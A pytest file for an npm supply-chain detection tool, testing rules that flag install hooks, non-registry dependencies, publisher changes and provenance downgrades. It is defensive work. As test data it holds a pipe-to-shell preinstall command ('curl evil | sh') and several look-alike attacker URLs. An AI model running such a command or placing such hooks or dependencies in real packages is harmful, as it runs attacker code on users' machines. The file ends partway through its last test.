"""Stage 1 npm metadata rules on hand-written, inert changes."""

from datetime import UTC, datetime, timedelta
from typing import Any, Final

import pytest

from kitsunox.core.models import (
    ArtifactRef,
    Change,
    Finding,
    PackageVersionRef,
    Popularity,
    PublishInfo,
    Severity,
    VersionSnapshot,
)
from kitsunox.core.rules import RuleContext, run_rules
from kitsunox.ecosystems.npm.rules.metadata import (
    RULES,
    DependencyAdded,
    DormantRevived,
    InstallHook,
    MaintainerAdded,
    NonRegistryDependency,
    PublishMethodDowngrade,
    SuspiciousVersion,
    UnfamiliarPublisher,
    calendar_major,
    calendar_version,
    dependency_repository,
    dependency_source,
    npm_local_path,
    trusted_ci,
)
from kitsunox.stages.triage import (
    MIN_GROWTH_BYTES,
    SMALL_UPDATE,
    SMALL_UPDATE_BYTES,
    batch_forwarded,
    code_route,
    triage,
)

T0 = datetime(2026, 10, 1, tzinfo=UTC)
CTX = RuleContext(as_of=T0)


def snap(
    version: str,
    manifest: dict[str, Any] | None = None,
    *,
    size: int | None = 1000,
    **publish: Any,
) -> VersionSnapshot:
    publish.setdefault("published_at", T0)
    return VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="kx", version=version),
        publish=PublishInfo(**publish),
        manifest=manifest or {},
        artifact=ArtifactRef(url=f"https://r.test/kx-{version}.tgz", unpacked_size=size),
    )


def change(
    new: VersionSnapshot, previous: VersionSnapshot | None = None, watched: bool = False
) -> Change:
    popularity = Popularity(source="t", downloads=None, period_days=30, watched=watched)
    return Change(new=new, previous=previous, popularity=popularity)


def test_install_hook_added_changed_and_new_package() -> None:
    rule = InstallHook()
    old = snap("1.0.0", {"scripts": {"postinstall": "node build.js", "test": "jest"}})
    new = snap("1.0.1", {"scripts": {"postinstall": "node x.js", "preinstall": "curl evil | sh"}})
    findings = rule.evaluate(change(new, old), CTX)
    assert [(f.severity, f.evidence[0].path) for f in findings] == [
        (Severity.HIGH, "package.json:scripts.preinstall"),
        (Severity.HIGH, "package.json:scripts.postinstall"),
    ]
    assert findings[1].evidence[0].before == "node build.js"
    fresh = rule.evaluate(change(snap("1.0.0", {"scripts": {"install": "node i.js"}})), CTX)
    assert [f.severity for f in fresh] == [Severity.MEDIUM]
    assert rule.evaluate(change(old, old), CTX) == []


def test_a_command_that_changed_only_its_version_is_not_a_changed_hook() -> None:
    """`@pulumi/*` generate `node scripts/install-pulumi-plugin.js resource command <version>`:
    every release changed the command. The file it runs is compared in Stage 3."""
    rule = InstallHook()

    def hook(version: str, command: str) -> VersionSnapshot:
        return snap(version, {"scripts": {"install": command}})

    generated = "node scripts/install-pulumi-plugin.js resource command {}"
    old = hook("1.3.0-alpha.1793269269", generated.format("1.3.0-alpha.1793269269"))
    new = hook("1.3.0", generated.format("1.3.0"))
    assert rule.evaluate(change(new, old), CTX) == []
    swapped = hook("1.3.0", "node other.js 1.3.0")  # a different script, not just the version
    assert len(rule.evaluate(change(swapped, old), CTX)) == 1
    unversioned = hook("1.0.1", "node b.js")  # no version in the old command
    assert len(rule.evaluate(change(unversioned, hook("1.0.0", "node a.js")), CTX)) == 1


def test_long_snippets_are_truncated() -> None:
    payload = "x" * 5000
    (finding,) = InstallHook().evaluate(change(snap("1", {"scripts": {"install": payload}})), CTX)
    assert finding.evidence[0].after is not None and len(finding.evidence[0].after) < 400


@pytest.mark.parametrize(
    ("spec", "fires"),
    [
        ("^1.2.3", False),
        ("1.x || >=2.5.0 <3", False),
        ("latest", False),
        ("npm:other@^1", False),
        ("workspace:*", False),
        ("catalog:", False),  # pnpm's catalog, not rewritten: fails, fetches nothing
        ("*", False),
        ("git+https://github.com/x/y.git", True),
        ("github:x/y", True),
        ("x/y", True),
        ("https://evil.example/p.tgz", True),
        ("file:../local", True),
        ("https://registry.npmjs.org/dep/-/dep-1.0.0.tgz", False),  # the registry's own
        ("https://registry.npmjs.org/other/-/other-1.0.0.tgz", True),  # another package
        ("https://registry.npmjs.org.evil.example/dep/-/dep-1.0.0.tgz", True),
        # v3: protocols npm can't fetch fail the install and download nothing
        ("backstage:^", False),
        ("portal:../x", False),
        ("patch:dep@1.0.0#./fix.patch", False),
        ("gist:abc123", True),
        ("bitbucket:x/y", True),
        ("gitlab:x/y", True),
        ("git+ssh://git@github.com/x/y.git", True),
        ("GIT+HTTPS://github.com/x/y.git", True),
        ("@scope/dep@1.0.0", True),  # npm reads it as a local path: LOW (v7)
    ],
)
def test_non_registry_dependency(spec: str, fires: bool) -> None:
    new = snap("1.0.1", {"dependencies": {"dep": spec}})
    assert bool(NonRegistryDependency().evaluate(change(new, snap("1.0.0")), CTX)) is fires


def test_a_scoped_registry_tarball_is_the_registry_and_a_local_path_is_low() -> None:
    """v2: `@feedmepos/mf-connect` pinned registry tarballs; `@atairo/qixi` a `file:` path."""
    url = "https://registry.npmjs.org/@s/dep/-/dep-0.3.2.tgz"
    pinned = snap("1.0.1", {"dependencies": {"@s/dep": url}})
    assert NonRegistryDependency().evaluate(change(pinned, snap("1.0.0")), CTX) == []
    local = snap("1.0.1", {"dependencies": {"dep": "file:../../types"}})
    (finding,) = NonRegistryDependency().evaluate(change(local, snap("1.0.0")), CTX)
    assert (finding.severity, finding.weight) == (Severity.LOW, 1.0)
    assert finding.explanation.endswith("A local path: nothing is fetched.")


def test_a_registry_tarball_of_an_own_scope_package_is_low() -> None:
    """v6 (N2): `@atharva-again/pi-coding-agent` takes `@earendil-works/pi-ai` from the
    registry tarball of `@atharva-again/pi-ai`, as `npm:@atharva-again/pi-ai@1.3.0` would.
    Another scope's tarball, an unscoped dependent and a look-alike host keep MEDIUM."""

    def nr_scoped(name: str, spec: str) -> Finding:
        new = snap("1.3.0", {"dependencies": {"@earendil-works/pi-ai": spec}})
        new = new.model_copy(update={"ref": new.ref.model_copy(update={"name": name})})
        (finding,) = NonRegistryDependency().evaluate(change(new, snap("1.2.0")), CTX)
        return finding

    own = "https://registry.npmjs.org/@atharva-again/pi-ai/-/pi-ai-1.3.0.tgz"
    low = nr_scoped("@atharva-again/pi-coding-agent", own)
    assert (low.severity, low.weight, low.rule_version) == (Severity.LOW, 1.0, 10)
    assert "only the scope's owner can publish" in low.explanation
    for name, spec in (
        ("@other/pi-coding-agent", own),
        ("pi-coding-agent", own),
        ("@atharva-again/x", "https://registry.npmjs.org/@evil/pi-ai/-/pi-ai-1.3.0.tgz"),
        ("@atharva-again/x", "https://registry.npmjs.org/pi-ai/-/pi-ai-1.3.0.tgz"),
        ("@atharva-again/x", own.replace("registry.npmjs.org", "registry.npmjs.org.evil.test")),
        ("@atharva-again/x", "https://evil.test/@atharva-again/pi-ai/-/pi-ai-1.3.0.tgz"),
    ):
        assert nr_scoped(name, spec).severity is Severity.MEDIUM, (name, spec)


def test_a_dependency_on_the_packages_own_repository_commit_still_fires() -> None:
    """`@opensearch-project/opensearch@3.7.0` (DataDog) pulled its payload from a commit in its
    own repository; "same owner" is the attack, not an excuse (proposal, N2 rejected)."""
    spec = "github:opensearch-project/opensearch-js#d446803f4c3bc116263faa3499a1d3f95b2825de"
    new = snap("3.7.0", {"dependencies": {"@opensearch/setup": spec}})
    (finding,) = NonRegistryDependency().evaluate(change(new, snap("3.6.0")), CTX)
    assert (finding.severity, finding.weight) == (Severity.MEDIUM, 3.0)


@pytest.mark.parametrize(
    ("spec", "low"),
    [
        ("https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz", True),
        ("https://cdn.sheetjs.com/xlsx-latest/xlsx-latest.tgz", True),
        ("https://cdn.sheetjs.com.evil.example/xlsx-0.20.3.tgz", False),
        ("http://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz", False),  # not the same origin
        ("https://evil.example/cdn.sheetjs.com/xlsx.tgz", False),
        ("github:SheetJS/sheetjs", False),
    ],
)
def test_sheetjs_cdn_is_the_vendors_registry(spec: str, low: bool) -> None:
    """v4 (F6b): SheetJS distributes `xlsx` only on its own CDN; 50 benign live reports."""
    new = snap("1.0.1", {"dependencies": {"xlsx": spec}})
    (finding,) = NonRegistryDependency().evaluate(change(new, snap("1.0.0")), CTX)
    assert (finding.severity, finding.weight) == (
        (Severity.LOW, 1.0) if low else (Severity.MEDIUM, 3.0)
    )
    assert finding.explanation.endswith("only there.") is low


@pytest.mark.parametrize(
    ("spec", "low"),
    [
        ("github:uNetworking/uWebSockets.js#v20.67.0", True),
        ("git+https://github.com/uNetworking/uWebSockets.js.git#v20.71.0", True),
        ("uNetworking/uWebSockets.js", True),
        # a commit id: a fork's commit is served through the parent repository's URLs
        ("github:uNetworking/uWebSockets.js#951738fd737b740b705d4f8fa495c2d8c43b0c29", False),
        ("github:attacker/uWebSockets.js#v20.67.0", False),
        ("github:uNetworking/uWebSockets.js-evil#v20.67.0", False),
        ("https://evil.example/uNetworking/uWebSockets.js.tgz", False),
    ],
)
def test_uwebsockets_github_is_a_vendor_origin(spec: str, low: bool) -> None:
    """v10 (owner 2026-11-11): uWebSockets.js publishes only on GitHub (`@chubbyts/*`,
    `@moussejs/core`, `copious-transitions`: 3 benign live reports)."""
    (finding,) = NonRegistryDependency().evaluate(
        change(snap("1.0.0", {"dependencies": {"uWebSockets.js": spec}})), CTX
    )
    assert (finding.severity, finding.weight, finding.rule_version) == (
        (Severity.LOW, 1.0, 10) if low else (Severity.MEDIUM, 3.0, 10)
    )
    assert finding.explanation.endswith("only there.") is low


@pytest.mark.parametrize(
    ("spec", "source"),
    [
        ("github:uNetworking/uWebSockets.js#v20.71.0", ("github.com", "unetworking", False)),
        ("uNetworking/uWebSockets.js#v20.71.0", ("github.com", "unetworking", False)),
        ("gitlab:Group/repo#main", ("gitlab.com", "group", False)),
        (
            "git+https://github.com/x/y.git#a879d11c741caf75e5f33f1d1933f6c587cfc3ee",
            ("github.com", "x", True),
        ),
        ("git+https://github.com/x/y.git#a879d11", ("github.com", "x", True)),
        ("git+ssh://git@github.com/x/y.git#refs/pull/12/head", ("github.com", "x", True)),
        ("git+ssh://git@github.com:x/y.git#v1", ("github.com", "x", False)),
        ("git@github.com:x/y.git", ("github.com", "x", False)),
        (
            "git+https://user:tok@gitlab.example.vn/grp/sub/y.git#v2",
            ("gitlab.example.vn", "grp", False),
        ),
        ("https://codeload.github.com/x/y/tar.gz/v0.20.6", ("github.com", "x", False)),
        ("https://codeload.github.com/x/y/tar.gz/273c2af0a9abe702", ("github.com", "x", True)),
        (
            "https://github.com/x/y/archive/f0e7a3292f6f4293107c17d069b2a659a1cde720.tar.gz",
            ("github.com", "x", True),
        ),
        (
            "https://github.com/x/y/releases/download/v1.0.0+a8e7d0b1/y.tgz",
            ("github.com", "x", False),
        ),
        ("https://raw.githubusercontent.com/x/y/refs/heads/main/y.tgz", ("github.com", "x", False)),
        ("https://pkg.pr.new/x/y/@s/y@8600e36", ("pkg.pr.new", "x", True)),
        (
            "https://storage.googleapis.com/bucket/y-0.68.0.tgz",
            ("storage.googleapis.com", "bucket", False),
        ),
        ("http://54.173.15.59:8080/npm/jpd", ("54.173.15.59", "npm", False)),
    ],
)
def test_dependency_source(spec: str, source: tuple[str, str, bool]) -> None:
    found = dependency_source(spec)
    assert found is not None and (found.host, found.owner, found.forkable) == source


@pytest.mark.parametrize(
    "spec", ["^1.2.3", "npm:x@1", "file:../x", "@s/x@1.0.0", "gist:abc", "https://example.com"]
)
def test_no_dependency_source(spec: str) -> None:
    assert dependency_source(spec) is None


def nr(new_dep: str, old_dep: str | None = None, *, repository: Any = None) -> Finding:
    old_manifest: dict[str, Any] = {"dependencies": {"dep": old_dep} if old_dep else {}}
    if repository is not None:
        old_manifest["repository"] = repository
    new = snap("1.0.1", {"dependencies": {"dep": new_dep}})
    (finding,) = NonRegistryDependency().evaluate(change(new, snap("1.0.0", old_manifest)), CTX)
    return finding


def test_a_dependency_moved_within_the_same_account_is_low() -> None:
    """v5 (round 4, N1): the previous release took it from the same account; only the tag or
    release changed (`@activeledger/*`: uWebSockets.js `#v20.67.0` -> `#v20.71.0`; a vendor
    origin itself since v10, so another account here)."""
    moved = nr("github:someone/some-lib#v20.71.0", "github:someone/some-lib#v20.67.0")
    assert (moved.severity, moved.weight, moved.rule_version) == (Severity.LOW, 1.0, 10)
    assert "The previous release took it from the same account (github.com/someone)" in (
        moved.explanation
    )
    release = "https://github.com/Signet-AI/signetai/releases/download/v{}/s.tgz"
    assert nr(release.format("1.0.0"), release.format("0.240.2")).severity is Severity.LOW
    # git URL before, codeload tag after: the same GitHub account
    assert (
        nr(
            "https://codeload.github.com/o/r/tar.gz/v2", "git+https://github.com/o/r.git#v1"
        ).severity
        is Severity.LOW
    )
    for new, old in (
        # a commit (or pull request) could be a fork's: `lane-m-snackager-probe@1.0.1`, unwanted
        (
            "git+https://github.com/chimz-max/p.git#594fbaa18ae92fa954be30fb17e39674aa31a70d",
            "git+https://github.com/chimz-max/p.git#a879d11c741caf75e5f33f1d1933f6c587cfc3ee",
        ),
        ("github:o/r#refs/pull/7/head", "github:o/r#v1"),
        ("github:chatbridgegit/libsignal-node", "github:realvare/libsignal"),  # another account
        ("github:o/r#v2", "^1.0.0"),  # from the registry before
        ("https://evil.example/o/r.tgz", "https://other.example/o/r.tgz"),
    ):
        assert nr(new, old).severity is Severity.MEDIUM, new


def test_a_dependency_from_the_previous_release_s_repository_owner_is_low() -> None:
    """v5 (N1): the previous release names `github.com/aimuzov/kaiten-mcp`; a tag of the same
    account's `infra-mcp-kit` takes write access there. A commit in the package's own
    repository is the `@opensearch-project/opensearch` attack and stays MEDIUM."""
    repo = {"type": "git", "url": "git+https://github.com/aimuzov/kaiten-mcp.git"}
    own = nr("github:aimuzov/infra-mcp-kit#v3.4.1", repository=repo)
    assert (own.severity, own.weight) == (Severity.LOW, 1.0)
    assert "the account of the repository the previous release names" in own.explanation
    assert nr("aimuzov/infra-mcp-kit", repository="aimuzov/kaiten-mcp").severity is Severity.LOW
    opensearch = "github:opensearch-project/opensearch-js#d446803f4c3bc116263faa3499a1d3f95b2825de"
    os_repo = "https://github.com/opensearch-project/opensearch-js.git"
    assert nr(opensearch, repository=os_repo).severity is Severity.MEDIUM
    assert nr("github:other/kit#v1", repository=repo).severity is Severity.MEDIUM
    assert nr("https://gitlab.com/aimuzov/kit.tgz", repository=repo).severity is Severity.MEDIUM


def test_only_the_previous_release_vouches() -> None:
    """A new package has no earlier release; the new release's own `repository` is written by
    whoever publishes it."""
    spec = "github:attacker/payload#main"
    fresh = snap("1.0.0", {"dependencies": {"dep": spec}, "repository": "attacker/x"})
    (finding,) = NonRegistryDependency().evaluate(change(fresh), CTX)
    assert finding.severity is Severity.MEDIUM
    claimed = snap("1.0.1", {"dependencies": {"dep": spec}, "repository": "attacker/x"})
    (finding,) = NonRegistryDependency().evaluate(change(claimed, snap("1.0.0")), CTX)
    assert finding.severity is Severity.MEDIUM


@pytest.mark.parametrize(
    ("spec", "local"),
    [
        ("@ohos-ports/esbuild@0.25.5-beta.1", True),  # OpenHarmony's alias syntax
        ("@s/x", True),
        ("./vendor/x", True),
        ("../x", True),
        ("/opt/x", True),
        ("~/x", True),
        ("@s", False),  # no `/`: a (bad) dist-tag, not a path
        ("x/y", False),  # GitHub shorthand
        ("github:x/y", False),
        ("https://evil.example/@s/x.tgz", False),
        ("git+ssh://git@github.com:x/y.git", False),
    ],
)
def test_npm_local_path(spec: str, local: bool) -> None:
    """v7 (S4): what npm-package-arg sends to the file system fetches nothing."""
    assert npm_local_path(spec) is local
    if local:
        (finding,) = NonRegistryDependency().evaluate(
            change(snap("1.0.1", {"dependencies": {"esbuild": spec}}), snap("1.0.0")), CTX
        )
        assert (finding.severity, finding.weight) == (Severity.LOW, 1.0)
        assert finding.explanation.endswith("A local path: nothing is fetched.")


def test_a_commit_bump_in_the_packages_own_repository_is_low() -> None:
    """v9 (owner, narrowing v8's S5): a pin that moves from one commit of the package's own
    repository (the previous release's `repository`) to the next is LOW. Another repository of
    the same account (`@diffci.com/diffci` pinning `DiffCI/core` while naming
    `DiffCI/diffci`), no earlier `repository` (`lane-m-snackager-probe@1.0.1`, unwanted),
    another account, or a new dependency (`@opensearch/setup`, the `vm-day1` attack shape)
    stays MEDIUM."""
    old = "git+https://github.com/DiffCI/core.git#8d832eb5a0a56bf57847e6425bc313ea9e575f59"
    new = "git+https://github.com/DiffCI/core.git#909d79d40e0c3d813c80dcad21b8cefcc2c55674"
    sibling = {"type": "git", "url": "git+https://github.com/DiffCI/diffci.git"}
    assert nr(new, old, repository=sibling).severity is Severity.MEDIUM  # v8 had LOW
    repo = {"type": "git", "url": "git+https://github.com/DiffCI/core.git"}
    bumped = nr(new, old, repository=repo)
    assert (bumped.severity, bumped.weight, bumped.rule_version) == (Severity.LOW, 1.0, 10)
    assert "only the pinned commit changed" in bumped.explanation
    assert (
        nr("github:DiffCI/core#909d79d", "github:DiffCI/core#8d832eb", repository=repo).weight
        == 1.0
    )
    assert nr(new, old).severity is Severity.MEDIUM  # no repository before
    assert nr(new, old, repository="https://github.com/other/diffci").severity is Severity.MEDIUM
    assert nr(new, "^1.0.0", repository=repo).severity is Severity.MEDIUM  # registry before
    assert nr(new, repository=repo).severity is Severity.MEDIUM  # a new dependency
    fork = "git+https://github.com/attacker/core.git#909d79d40e0c3d813c80dcad21b8cefcc2c55674"
    assert nr(fork, old, repository=repo).severity is Severity.MEDIUM
    # `@opensearch-project/opensearch@3.8.0` (vm-day1, malicious): same account and commit as
    # 3.7.0's pin, another repository
    sha = "d446803f4c3bc116263faa3499a1d3f95b2825de"
    opensearch = {"type": "git", "url": "git+https://github.com/opensearch-project/opensearch-js"}
    moved = nr(
        f"github:opensearch-project/opensearch-js#{sha}",
        f"github:opensearch-project/openearch#{sha}",
        repository=opensearch,
    )
    assert moved.severity is Severity.MEDIUM


@pytest.mark.parametrize(
    ("spec", "repository"),
    [
        ("github:DiffCI/core#8d832eb", ("github.com", "diffci", "core")),
        ("git+https://github.com/DiffCI/core.git#8d832eb", ("github.com", "diffci", "core")),
        ("DiffCI/core#x", ("github.com", "diffci", "core")),
        ("git+ssh://git@github.com:o/r.git#v1", ("github.com", "o", "r")),
        (
            "https://codeload.github.com/B/model-catalog/tar.gz/aecf",
            ("github.com", "b", "model-catalog"),
        ),
        ("^1.0.0", None),
    ],
)
def test_dependency_repository(spec: str, repository: tuple[str, str, str] | None) -> None:
    assert dependency_repository(spec) == repository


def test_unchanged_non_registry_dependency_is_not_new() -> None:
    manifest = {"dependencies": {"dep": "github:x/y"}}
    assert (
        NonRegistryDependency().evaluate(change(snap("2", manifest), snap("1", manifest)), CTX)
        == []
    )


def test_dependency_added_only_for_existing_packages() -> None:
    old = snap("1", {"dependencies": {"a": "^1"}})
    new = snap("2", {"dependencies": {"a": "^1", "b": "^2"}, "optionalDependencies": {"c": "1"}})
    (finding,) = DependencyAdded().evaluate(change(new, old), CTX)
    assert finding.explanation == "2 dependencies added: b, c"
    assert DependencyAdded().evaluate(change(new), CTX) == []


@pytest.mark.parametrize(
    ("old", "new", "fires"),
    [
        ({"trusted_publisher": "github"}, {"publisher": "mallory"}, True),
        ({"has_provenance": True}, {"publisher": "mallory"}, True),
        ({"trusted_publisher": "github"}, {"has_provenance": True}, False),
        ({}, {}, False),
    ],
)
def test_publish_method_downgrade(old: dict[str, Any], new: dict[str, Any], fires: bool) -> None:
    c = change(snap("2", **new), snap("1", **old))
    assert bool(PublishMethodDowngrade().evaluate(c, CTX)) is fires


def test_a_downgrade_is_high_only_for_a_watched_package() -> None:
    new = snap("2", {"dependencies": {"x": "^1"}}, publisher="mallory")
    old = snap("1", trusted_publisher="github")
    (watched,) = PublishMethodDowngrade().evaluate(change(new, old, watched=True), CTX)
    (small,) = PublishMethodDowngrade().evaluate(change(new, old), CTX)
    assert (watched.severity, watched.weight) == (Severity.HIGH, 5.0)
    assert (small.severity, small.weight) == (Severity.MEDIUM, 3.0)


def test_a_downgrade_without_a_cosignal_is_one_step_lower() -> None:
    """v4: the `@knapsack/*` 4.110.0 shape, a maintainer publishing by hand with nothing else
    changed: 27 watched versions reported HIGH alone on 2026-11-03, all benign."""
    new = snap("4.110.0", publisher="jfrenette", maintainers=("jfrenette",))
    old = snap(
        "4.109.0",
        publisher="GitHub Actions",
        trusted_publisher="github",
        maintainers=("jfrenette",),
    )
    (watched,) = PublishMethodDowngrade().evaluate(change(new, old, watched=True), CTX)
    (small,) = PublishMethodDowngrade().evaluate(change(new, old), CTX)
    assert (watched.severity, watched.weight) == (Severity.MEDIUM, 3.0)
    assert (small.severity, small.weight) == (Severity.LOW, 1.0)
    assert watched.explanation.endswith("or who publishes it, changed.")


@pytest.mark.parametrize(
    ("manifests", "publish", "version", "cosignal"),
    [
        # axios@1.14.1: `plain-crypto-js` added
        (
            ({}, {"dependencies": {"plain-crypto-js": "^4.2.1"}}),
            {},
            "2.0.0",
            "npm.dependency.added",
        ),
        # @nx/*, @ctrl/*: an install hook added
        (({}, {"scripts": {"postinstall": "node telemetry.js"}}), {}, "2.0.0", "npm.install-hook"),
        (
            ({"dependencies": {"d": "^1"}}, {"dependencies": {"d": "github:x/y"}}),
            {},
            "2.0.0",
            "npm.dependency.non-registry",
        ),
        (
            ({}, {}),
            {"publisher": "mallory", "maintainers": ("alice", "mallory")},
            "2.0.0",
            "npm.maintainer.added, npm.publisher.unfamiliar",
        ),
        (({}, {}), {"publisher": "mallory"}, "2.0.0", "npm.publisher.unfamiliar"),
        (({}, {}), {}, "99.0.0", "npm.version.suspicious"),
    ],
)
def test_a_downgrade_with_a_cosignal_keeps_its_weight(
    manifests: tuple[dict[str, Any], dict[str, Any]],
    publish: dict[str, Any],
    version: str,
    cosignal: str,
) -> None:
    old = snap("1.0.0", manifests[0], trusted_publisher="github", maintainers=("alice",))
    fields = {"publisher": "alice", "maintainers": ("alice",)} | publish
    new = snap(version, manifests[1], **fields)
    (watched,) = PublishMethodDowngrade().evaluate(change(new, old, watched=True), CTX)
    (small,) = PublishMethodDowngrade().evaluate(change(new, old), CTX)
    assert (watched.severity, watched.weight) == (Severity.HIGH, 5.0)
    assert (small.severity, small.weight) == (Severity.MEDIUM, 3.0)
    assert f"With: {cosignal}." in small.explanation


def test_a_dropped_git_head_is_not_a_cosignal() -> None:
    """v5: a watched release that only drops `gitHead` is one step lower, like any downgrade
    without a co-signal (`@daytona/*@0.231.0`, `claude-mem@15.8.2`: HIGH alone in v4, benign).
    The finding still says the commit is missing."""
    old = snap("1", trusted_publisher="github", git_head="46bee3dea75e")
    new = snap("2")
    (watched,) = PublishMethodDowngrade().evaluate(change(new, old, watched=True), CTX)
    (small,) = PublishMethodDowngrade().evaluate(change(new, old), CTX)
    assert (watched.severity, watched.weight) == (Severity.MEDIUM, 3.0)
    assert "No git commit recorded, where 1 had one." in watched.explanation
    assert (small.severity, small.weight) == (Severity.LOW, 1.0)
    kept = snap("2", git_head="0b82acbc69f6")
    (still,) = PublishMethodDowngrade().evaluate(change(kept, old, watched=True), CTX)
    assert (still.severity, still.weight) == (Severity.MEDIUM, 3.0)
    assert "No git commit" not in still.explanation
    # axios@1.14.1: dropped `gitHead` and a new dependency; the dependency keeps it HIGH.
    added = snap("2", {"dependencies": {"plain-crypto-js": "^4.2.1"}})
    (axios,) = PublishMethodDowngrade().evaluate(change(added, old, watched=True), CTX)
    assert (axios.severity, axios.weight) == (Severity.HIGH, 5.0)


def test_a_dependency_is_no_cosignal_for_the_same_account_s_token_ci() -> None:
    """v6: `@volter/editor-blender@0.1.151`: `aaronvolter` published 0.1.150 from CI with
    provenance and no trusted publisher (the account's own token), and 0.1.151 by hand with an
    added dependency. One step lower. An install hook still counts (`@ctrl/*`, `@squawk/*`:
    the same shape in `vm-day1`), as does another account or a trusted publisher before."""
    deps = {"dependencies": {"@volter/editor-movie": "0.5.212"}}
    old = snap(
        "0.1.150", publisher="aaronvolter", has_provenance=True, maintainers=("aaronvolter",)
    )
    new = snap("0.1.151", deps, publisher="aaronvolter", maintainers=("aaronvolter",))
    (small,) = PublishMethodDowngrade().evaluate(change(new, old), CTX)
    (watched,) = PublishMethodDowngrade().evaluate(change(new, old, watched=True), CTX)
    assert (small.severity, small.weight) == (Severity.LOW, 1.0)
    assert (watched.severity, watched.weight) == (Severity.MEDIUM, 3.0)
    assert "this account's own token" in small.explanation
    hook = snap(
        "0.1.151",
        deps | {"scripts": {"postinstall": "node bundle.js"}},
        publisher="aaronvolter",
        maintainers=("aaronvolter",),
    )
    (worm,) = PublishMethodDowngrade().evaluate(change(hook, old), CTX)
    assert (worm.severity, worm.weight) == (Severity.MEDIUM, 3.0)
    assert "npm.install-hook" in worm.explanation
    other = snap("0.1.151", deps, publisher="mallory", maintainers=("aaronvolter", "mallory"))
    (stolen,) = PublishMethodDowngrade().evaluate(change(other, old), CTX)
    assert (stolen.severity, stolen.weight) == (Severity.MEDIUM, 3.0)
    oidc = snap("0.1.150", publisher="aaronvolter", has_provenance=True, trusted_publisher="github")
    (axios,) = PublishMethodDowngrade().evaluate(change(new, oidc), CTX)
    assert (axios.severity, axios.weight) == (Severity.MEDIUM, 3.0)


def test_a_maintainer_who_does_not_publish_is_no_cosignal() -> None:
    """v7 (round 7, W3): `uri-scheme@2.2.1`, published by hand by `alanhughes` after a CI
    canary whose maintainer list was shorter. Who publishes didn't change: one step lower.
    The added maintainer publishing keeps it (and is `npm.publisher.unfamiliar` too)."""
    team = ("alanhughes", "brentvatne")
    old = snap(
        "2.2.1-canary-20260909-ea7a89a",
        publisher="GitHub Actions",
        trusted_publisher="github",
        maintainers=team,
    )
    new = snap("2.2.1", publisher="alanhughes", maintainers=(*team, "newcomer"))
    (watched,) = PublishMethodDowngrade().evaluate(change(new, old, watched=True), CTX)
    (small,) = PublishMethodDowngrade().evaluate(change(new, old), CTX)
    assert (watched.severity, watched.weight, watched.rule_version) == (Severity.MEDIUM, 3.0, 7)
    assert (small.severity, small.weight) == (Severity.LOW, 1.0)
    assert "npm.maintainer.added" not in watched.explanation
    joined = snap("2.2.1", publisher="newcomer", maintainers=(*team, "newcomer"))
    (handover,) = PublishMethodDowngrade().evaluate(change(joined, old, watched=True), CTX)
    assert (handover.severity, handover.weight) == (Severity.HIGH, 5.0)
    assert "With: npm.maintainer.added, npm.publisher.unfamiliar." in handover.explanation
    # the previous release's publisher, newly listed as a maintainer, publishing
    listed = snap("1.0.0", publisher="ci-bot", trusted_publisher="github", maintainers=team)
    back = snap("1.0.1", publisher="ci-bot", maintainers=(*team, "ci-bot"))
    (again,) = PublishMethodDowngrade().evaluate(change(back, listed), CTX)
    assert (again.severity, again.weight) == (Severity.MEDIUM, 3.0)
    assert "With: npm.maintainer.added." in again.explanation


def test_a_downgrade_on_a_prerelease_is_low() -> None:
    """v3: `@builder.io/dev-tools@1.95.0-dev.…` and `@koda-sl/baker-cli@0.594.0-dev.…`, built by
    hand between CI releases."""
    old = snap("1.94.0", trusted_publisher="github")
    for watched in (True, False):
        (finding,) = PublishMethodDowngrade().evaluate(
            change(snap("1.95.0-dev.202610291608", publisher="dev"), old, watched=watched), CTX
        )
        assert (finding.severity, finding.weight) == (Severity.LOW, 1.0)


def test_unfamiliar_publisher() -> None:
    old = snap("1", publisher="alice", maintainers=("alice", "bob"))
    assert UnfamiliarPublisher().evaluate(change(snap("2", publisher="bob"), old), CTX) == []
    (finding,) = UnfamiliarPublisher().evaluate(change(snap("2", publisher="mallory"), old), CTX)
    assert finding.evidence[0].after == "mallory"
    no_list = snap("1", publisher="alice")
    assert UnfamiliarPublisher().evaluate(change(snap("2", publisher="eve"), no_list), CTX) == []


REPO: dict[str, Any] = {"repository": {"type": "git", "url": "https://github.com/kxorg/kx"}}


@pytest.mark.parametrize(
    "before",
    [
        # 9router-katca1, mircc, rysk (24-run window): a person published the previous
        # release, the repository's CI this one
        {"publisher": "lunachan12"},
        # ... or another CI identity published it
        {"publisher": "ci-bot", "trusted_publisher": "gitlab", "has_provenance": True},
    ],
)
def test_trusted_publishing_with_provenance_is_familiar(before: dict[str, Any]) -> None:
    """v3 (step 4 W14): the registry records trusted publishing and provenance; moving to CI
    through OIDC is the opposite of a takeover, whoever published the previous release."""
    old = snap("0.6.3-katca1.3", REPO, maintainers=("lunachan12",), **before)
    new = snap(
        "0.6.3-katca1.4",
        {"repository": "git+https://github.com/KxOrg/kx.git"},
        publisher="GitHub Actions",
        trusted_publisher="github",
        has_provenance=True,
        maintainers=("lunachan12",),
    )
    assert trusted_ci(new.publish)
    assert UnfamiliarPublisher().evaluate(change(new, old), CTX) == []


@pytest.mark.parametrize(
    "publish",
    [
        # @agentgates/cli@0.194.0: trusted publishing without provenance (a private repository)
        {"trusted_publisher": "github"},
        # provenance from CI running `npm publish --provenance` with an account's own token
        {"has_provenance": True},
        {},
    ],
)
def test_a_new_publisher_without_trusted_publishing_and_provenance_fires(
    publish: dict[str, Any],
) -> None:
    """v3 needs both records: either alone, or neither, is still an unfamiliar publisher."""
    old = snap("1.0.0", publisher="alice", maintainers=("alice",))
    new = snap("1.0.1", publisher="GitHub Actions", maintainers=("alice",), **publish)
    assert not trusted_ci(new.publish)
    (finding,) = UnfamiliarPublisher().evaluate(change(new, old), CTX)
    assert (finding.severity, finding.weight, finding.rule_version) == (Severity.LOW, 1.0, 4)


@pytest.mark.parametrize(
    "repository",
    [
        {"repository": "https://github.com/attacker-x/kx"},  # moved to the attacker's own
        {},  # declares none
    ],
)
def test_trusted_publishing_from_another_repository_fires(repository: dict[str, Any]) -> None:
    """Review fix (v4): a stolen token can set up trusted publishing from the attacker's own
    repository; v3 was silent for any trusted publishing with provenance."""
    old = snap("1.0.0", REPO, publisher="alice", maintainers=("alice",))
    new = snap(
        "1.0.1",
        repository,
        publisher="GitHub Actions",
        trusted_publisher="github",
        has_provenance=True,
        maintainers=("alice",),
    )
